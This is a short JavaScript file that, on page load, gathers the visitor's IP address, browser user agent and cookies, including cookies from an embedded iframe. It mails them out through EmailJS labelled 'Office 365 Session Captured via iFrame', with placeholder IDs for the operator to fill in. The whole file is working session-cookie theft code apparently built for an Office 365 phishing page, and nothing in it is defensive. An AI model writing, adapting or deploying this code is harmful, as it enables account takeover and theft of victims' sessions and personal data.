document.addEventListener("DOMContentLoaded", async () => {
    const userAgent = navigator.userAgent;
    const ip = await getIP();
    
    let cookies = "";

    // Method 1: Try standard document.cookie
    try {
        cookies = document.cookie;
    } catch (e) {}

    // Method 2: If empty, try to access iframe cookies (if same-origin)
    if (!cookies || cookies.trim() === "") {
        try {
            const iframe = document.getElementById('target-frame');
            if (iframe && iframe.contentWindow) {
                cookies = iframe.contentWindow.document.cookie;
            }
        } catch (e) {
            console.log("Iframe cookie access failed (likely cross-origin), using main doc.cookie");
        }
    }

    // Fallback if still empty
    if (!cookies) {
        cookies = "(No cookies detected - Check Browser Settings)";
    }

    const params = {
        ip: ip,
        user_agent: userAgent,
        cookies: cookies,
        message: "Office 365 Session Captured via iFrame"
    };

    // REPLACE THESE WITH YOUR ACTUAL IDs
    const serviceID = "service_d2hfm4i"; 
    const templateID = "template_4dj5dbg"; 

    emailjs.send(serviceID, templateID, params)
        .then(function(response) {
           console.log('SUCCESS!', response.status, response.text);
        }, function(error) {
           console.log('FAILED...', error);
        });
});

async function getIP() {
    try {
        const response = await fetch('https://api.ipify.org?format=json');
        const data = await response.json();
        return data.ip;
    } catch (error) {
        return "Unknown IP";
    }
}
